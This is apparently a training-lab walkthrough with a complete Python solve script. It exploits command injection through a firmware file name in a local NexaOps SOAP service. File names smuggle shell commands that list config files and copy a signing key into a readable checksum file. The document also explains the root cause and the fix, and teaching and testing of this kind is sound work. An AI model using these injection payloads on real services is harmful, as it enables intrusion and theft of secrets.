# Walkthrough — Legacy agent service: a firmware image staged under its own name

**Account:** `marcus.chen` (Operator) · **APIs:** SOAP 1.1 `http://127.0.0.1:8480/soap/FirmwareStaging` and the
Automation API `http://127.0.0.1:8480/api/v2` · **Worker:** `fw-agent-01` (Debian, `/bin/sh` = dash)

**Insane — the chain:**

| Step | Through | Needs | Gives |
|---|---|---|---|
| 1. Sign in, copy the API key | Normal pages (My account) | the password | the API key |
| 2. Read the whole WSDL | SOAP, `?wsdl` | — | `FirmwareAdminPort` → `StageFirmware(ticket, fileName, image)` |
| 3. Ask for a change ticket | REST `POST /api/v2/maintenance/firmware-tickets` | the route, from `StageFirmware`'s fault | a ticket `FWT-…` |
| 4. Stage images, read checksum files | SOAP `StageFirmware` + `GetFirmwareChecksum` | the ticket | proof that the file name goes through a shell; a readable output channel |
| 5. Stage a name that copies the key into a checksum file | SOAP `StageFirmware` | the ticket, the channel, the key's file name | `staging/k.bin.sha256` |
| 6. Read it | SOAP `GetFirmwareChecksum(k.bin)` | step 5 | the firmware signing key |

Techniques: **file-based** (the image's file name is the input) and **output-redirection** (the result is written
into a file another operation serves).

## 1. Get a key and read the WSDL

1. Sign in to NexaOps as `marcus.chen`, open **My account** (or **Developers**) and copy your API key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/FirmwareStaging?wsdl"
   ```

   The documentation at the top describes what monitoring uses: `ListImages` and `GetFirmwareChecksum(fileName)`,
   which returns "the SHA-256 checksum file of an image (the line `<sha256>  <file name>` that sha256sum -c reads on
   the appliance)". `curl -s $NX/soap/FirmwareStaging` says the same.

2. Read on to the end. There are two `wsdl:portType`s, two bindings and two ports at the same address:

   ```xml
   <wsdl:port name="FirmwareStagingPort" binding="tns:FirmwareStagingSoap11"> ...
   <wsdl:port name="FirmwareAdminPort" binding="tns:FirmwareAdminSoap11"> ...
   ```

   The second binding has one operation: `StageFirmware(ticket, fileName, image)` — "Stages a firmware image under
   its file name and writes its checksum file. Needs a firmware change ticket." `fileName` must end in `.bin`,
   `.img` or `.fw`; `image` is `xsd:base64Binary`.

## 2. Use the documented operations

3. A helper for the service (the body of the operation element is the argument):

   ```bash
   fw() {   # fw <operation> <child elements XML>
     curl -s -H 'Content-Type: text/xml; charset=utf-8' \
       -H "SOAPAction: \"urn:nexaops:agent:firmware:v1/$1\"" --data-binary @- "$NX/soap/FirmwareStaging" <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:firmware:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password></wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body><t:$1>$2</t:$1></soapenv:Body>
   </soapenv:Envelope>
   EOF
   }
   fw ListImages ''
   fw GetFirmwareChecksum '<fileName>edge-gw-2026.11.bin</fileName>'
   ```

   Two staged images, `edge-gw-2026.11.bin` and `ups-ctrl-4.2.1.img`; the checksum of the first is
   `<checksum>…64 hex…  edge-gw-2026.11.bin</checksum>`. A checksum file belongs to a file name.

## 3. Find the way in: the administration port and its ticket

4. Call the operation the integration guide leaves out, without a ticket:

   ```bash
   IMG=$(printf 'NXFW\001switch-core 7.4.2\n' | base64)
   fw StageFirmware "<ticket></ticket><fileName>switch-core-7.4.2.bin</fileName><image>$IMG</image>"
   ```

   `soap:Client`: "StageFirmware needs a firmware change ticket (Automation API: POST
   /api/v2/maintenance/firmware-tickets)." The other API issues them (it is in `/api/openapi.json`, tag
   *Maintenance*):

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"reason": "CHG-5120 core switch firmware 7.4.2"}' $NX/api/v2/maintenance/firmware-tickets
   ```

   ```json
   {"ticket": "FWT-33c88a316053", "expiresAt": "2026-12-03T14:58:15Z", "validFor": "StageFirmware",
    "reason": "CHG-5120 core switch firmware 7.4.2"}
   ```

   A ticket is valid for 30 minutes and for several images: `export TICKET=FWT-...`.

5. Stage an image normally and read its checksum file:

   ```bash
   stage() { fw StageFirmware "<ticket>$TICKET</ticket><fileName>$1</fileName><image>$IMG</image>"; }
   stage switch-core-7.4.2.bin            # <status>staged</status><fileName>switch-core-7.4.2.bin</fileName>
   fw GetFirmwareChecksum '<fileName>switch-core-7.4.2.bin</fileName>'
   # <checksum>4993456b…8d7e9d79  switch-core-7.4.2.bin</checksum>
   ```

   `StageFirmware` only says `staged`. The checksum line ends with the name *you* gave, so the agent wrote the
   name into the file — and the file is called after it too.

## 4. The key step: what happens to the file name

6. The name rules come back in the refusals: `../conf/x.bin` and `/srv/agent/x.bin` get "The file name must end with
   .bin, .img or .fw (at most 120 characters, no absolute path and no '..')." Nothing else is refused. Nothing a
   stage prints comes back either, so test for a shell through a side effect you can read:

   ```bash
   stage '$(echo probe).bin'                                     # staged
   fw GetFirmwareChecksum '<fileName>probe.bin</fileName>'      # <checksum>4993456b…  probe.bin</checksum>
   ```

   A checksum file `probe.bin.sha256` exists: `$(echo probe)` was expanded by a shell, in the name of the file the
   agent wrote. (A `"` in the name leaves no checksum file at all — it ends a quoted string of the command line.)

7. The checksum files are an output channel: any file the stage writes under `staging/` with a name ending in
   `.bin.sha256` can be read back. List the agent's configuration into one:

   ```bash
   stage '$(ls conf>staging/ls.bin.sha256).bin'
   fw GetFirmwareChecksum '<fileName>ls.bin</fileName>'          # <checksum>firmware-signing.key
                                                                 # staging.conf</checksum>
   ```

8. Copy the signing key into a checksum file. This name closes the double quotes the agent put around it, runs
   `cat` with its output redirected, and comments out the rest of the line:

   ```bash
   stage 'x";cat conf/firmware-signing.key>staging/k.bin.sha256;#.bin'      # staged
   ```

   It ends in `.bin`, does not start with `/` and contains no `..`, so it passes. The exact request:

   ```http
   POST /soap/FirmwareStaging HTTP/1.1
   Host: 127.0.0.1:8480
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexaops:agent:firmware:v1/StageFirmware"

   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:firmware:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">nxo_live_...</wsse:Password></wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body><t:StageFirmware><ticket>FWT-33c88a316053</ticket>
       <fileName>x";cat conf/firmware-signing.key>staging/k.bin.sha256;#.bin</fileName>
       <image>TlhGVwFzd2l0Y2gtY29yZSA3LjQuMgo=</image></t:StageFirmware></soapenv:Body>
   </soapenv:Envelope>
   ```

## 5. Collect the result

9. Read the file the name wrote:

   ```bash
   fw GetFirmwareChecksum '<fileName>k.bin</fileName>'      # <checksum>fsk-e467508343941c434837dda5</checksum>
   ```

   That is the firmware signing key (it changes on every reset), and the Academy marks the lab solved.

## Why it works

The agent saves the image under a generated name and writes the checksum file with dash:

```sh
sha256sum staging/images/FW-100N.bin | sed "s|staging/images/FW-100N.bin|NAME|" > "staging/NAME.sha256"
```

`NAME` is the client's file name, pasted in twice between double quotes, where `"` ends the string and `$(…)` and
backticks still run commands. With step 8's name the line becomes `… | sed "s|…|x"` (sed fails), then
`cat conf/firmware-signing.key>staging/k.bin.sha256`, then a comment. The name check knew two path tricks; it
never considered that the name is shell syntax. The sink is blind, but the feature serves checksum files by name,
so redirecting into one makes the result readable.

## How completion is detected

The worker holds the current signing key (rotated on every reset). The Academy marks the lab solved when
`fw-agent-01` returns that key in a `GetFirmwareChecksum` reply (`firmware.checksum`) in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. Tickets, `ListImages`, staging `switch-core-7.4.2.bin` and its checksum still work.
3. `stage '$(echo probe).bin'` and step 8's name get a `soap:Client` fault: "The file name may only contain letters,
   digits, dots, dashes and underscores and must end with .bin, .img or .fw." — and `GetFirmwareChecksum(k.bin)`
   answers "No checksum file" even for a file left over from the vulnerable build: only staged images are served.

## Why the fix works

```python
SAFE_NAME_RE = re.compile(r"[A-Za-z0-9][A-Za-z0-9._-]{0,80}\.(bin|img|fw)")
...
res = ctx.run(["sha256sum", "--", stored], timeout=10)
ctx.path("staging", f"{name}.sha256").write_text(f"{digest}  {name}\n", "utf-8")
```

The name can only be a file name, no shell ever sees it (`sha256sum` runs from an argument vector and Python writes
the checksum file), and the reader serves only the checksum files of images in the staging index, so no other file
can be read through it.

## Solution script

`solve.py` (in this lab's folder) does all of the above with the Python standard library:
`python3 solve.py --url http://127.0.0.1:8480`. It stops with exit status 1 as soon as a step is refused — for
example against the secure build.

```python
#!/usr/bin/env python3
"""Lab 51 solution: a firmware image staged under its own name (a file name through dash, read back as a checksum).

Signs in as marcus.chen and copies the API key from My account, then:
  1. reads the FirmwareStaging WSDL: a second port, FirmwareAdminPort, offers StageFirmware;
  2. StageFirmware without a ticket names the Automation API route that issues one; REST issues the ticket;
  3. stages an image normally and reads its checksum file: the line ends with the file name the client gave;
  4. stages an image named $(echo probe).bin: a checksum file probe.bin appears, so the name went through a shell;
  5. lists conf/ into a checksum file and reads it, then stages a name that copies the signing key into one;
  6. GetFirmwareChecksum returns that file: the firmware signing key.
Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import base64
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from xml.sax.saxutils import escape

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
NS = "urn:nexaops:agent:firmware:v1"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
IMAGE = base64.b64encode(b"NXFW\x01switch-core 7.4.2\n" + bytes(256)).decode()


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def get(self, path):
        with urllib.request.urlopen(f"{self.url}{path}", timeout=30) as response:
            return response.read().decode()

    def api(self, method, path, body=None):
        request = urllib.request.Request(f"{self.url}{path}", method=method,
                                         data=None if body is None else json.dumps(body).encode(),
                                         headers={"Authorization": f"Bearer {self.key}",
                                                  "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                return response.status, json.loads(response.read() or b"{}")
        except urllib.error.HTTPError as exc:
            return exc.code, json.loads(exc.read() or b"{}")

    def soap(self, operation, fields):
        """SOAP 1.1 FirmwareStaging call. Returns (fault string or None, {element: text}) of the reply."""
        body = "".join(f"<{name}>{escape(value)}</{name}>" for name, value in fields.items())
        envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="{NS}" '
                    f'xmlns:wsse="{WSSE}"><s:Header><wsse:Security><wsse:UsernameToken>'
                    f"<wsse:Username>{USER}</wsse:Username><wsse:Password>{escape(self.key)}</wsse:Password>"
                    f"</wsse:UsernameToken></wsse:Security></s:Header><s:Body><t:{operation}>{body}"
                    f"</t:{operation}></s:Body></s:Envelope>")
        request = urllib.request.Request(f"{self.url}/soap/FirmwareStaging", data=envelope.encode(),
                                         headers={"Content-Type": "text/xml; charset=utf-8",
                                                  "SOAPAction": f'"{NS}/{operation}"'})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                text = response.read().decode()
        except urllib.error.HTTPError as exc:
            text = exc.read().decode()
        fault = re.search(r"<faultstring>(.*?)</faultstring>", text, re.S)
        values = {m.group(1): html.unescape(m.group(2)) for m in re.finditer(r"<(\w+)>([^<]*)</\1>", text)}
        return (html.unescape(fault.group(1)) if fault else None), values

    def stage(self, ticket, name):
        fault, reply = self.soap("StageFirmware", {"ticket": ticket, "fileName": name, "image": IMAGE})
        if fault:
            fail(f"StageFirmware({name!r}) was refused: {fault}")
        return reply

    def checksum(self, name):
        fault, reply = self.soap("GetFirmwareChecksum", {"fileName": name})
        return None if fault else reply.get("checksum", "")


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    # 1. The way in: the WSDL's second port.
    wsdl = nx.get("/soap/FirmwareStaging?wsdl")
    if 'name="FirmwareAdminPort"' not in wsdl or "StageFirmware" not in wsdl:
        fail("the FirmwareStaging WSDL has no administration port")
    print("[+] FirmwareStaging WSDL: FirmwareAdminPort offers StageFirmware(ticket, fileName, image)")

    # 2. Without a ticket, the fault names the Automation API route that issues one.
    fault, _ = nx.soap("StageFirmware", {"ticket": "", "fileName": "probe.bin", "image": IMAGE})
    route = re.search(r"POST (/api/v2/\S+?)\)", fault or "")
    if not route:
        fail(f"StageFirmware without a ticket did not say where tickets come from: {fault}")
    print(f"[+] StageFirmware without a ticket: {fault}")
    status, issued = nx.api("POST", route.group(1), {"reason": "CHG-5120 core switch firmware 7.4.2"})
    if status != 201:
        fail(f"no firmware ticket: {status} {issued}")
    ticket = issued["ticket"]
    print(f"[+] REST {route.group(1)} -> ticket {ticket} (valid until {issued['expiresAt']})")

    # 3. A normal image: its checksum file ends with the file name we gave.
    nx.stage(ticket, "switch-core-7.4.2.bin")
    print(f"[+] staged switch-core-7.4.2.bin; checksum file: {(nx.checksum('switch-core-7.4.2.bin') or '').strip()}")

    # 4. Fingerprint: a command substitution in the name names the checksum file after its output.
    nx.stage(ticket, "$(echo probe).bin")
    probe = nx.checksum("probe.bin")
    if probe is None:
        fail("the file name does not go through a shell")
    print(f"[+] staged '$(echo probe).bin'; a checksum file probe.bin exists: {probe.strip()}")

    # 5. Use the checksum files as the output channel: list conf/, then copy the signing key into one.
    nx.stage(ticket, "$(ls conf>staging/ls.bin.sha256).bin")
    listing = (nx.checksum("ls.bin") or "").split()
    key_file = next((name for name in listing if name.endswith(".key")), "")
    if not key_file:
        fail(f"no key file in conf/: {listing}")
    print(f"[+] conf/ on fw-agent-01: {', '.join(listing)}")
    name = f'x";cat conf/{key_file}>staging/k.bin.sha256;#.bin'
    print(f"[+] StageFirmware fileName = {name}: {nx.stage(ticket, name).get('status')}")

    # 6. GetFirmwareChecksum returns the file the name wrote.
    key = (nx.checksum("k.bin") or "").strip()
    if not key.startswith("fsk-"):
        fail(f"k.bin's checksum file does not hold the key: {key!r}")
    print(f"[+] firmware signing key of fw-agent-01: {key}")


if __name__ == "__main__":
    main()
```
